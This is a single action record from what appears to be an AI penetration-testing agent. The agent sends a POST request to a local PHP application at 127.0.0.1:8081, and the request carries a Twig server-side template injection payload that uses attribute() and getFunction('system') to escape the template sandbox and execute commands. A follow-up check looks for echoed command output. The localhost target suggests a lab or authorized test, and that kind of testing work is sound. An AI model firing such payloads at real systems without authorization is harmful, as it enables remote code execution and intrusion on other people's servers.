# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试attribute()函数绕过Twig沙箱

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察/sku_system.php是否回显命令执行结果或Twig报错差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"POST\", \"post-params\": \"sku={{attribute(_self,'env').getFunction('system').callable|default('none')}}\u0026name=ssti_attr_test\u0026description=test\", \"redirect-times\": 3, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:8081/sku_add.php\"}","human_readable_thought":"测试attribute()函数绕过Twig沙箱","identifier":"twig_attribute_callback_test","next_movements":[{"id":"twig_attribute_callback_test","op":"doing"}]}
```

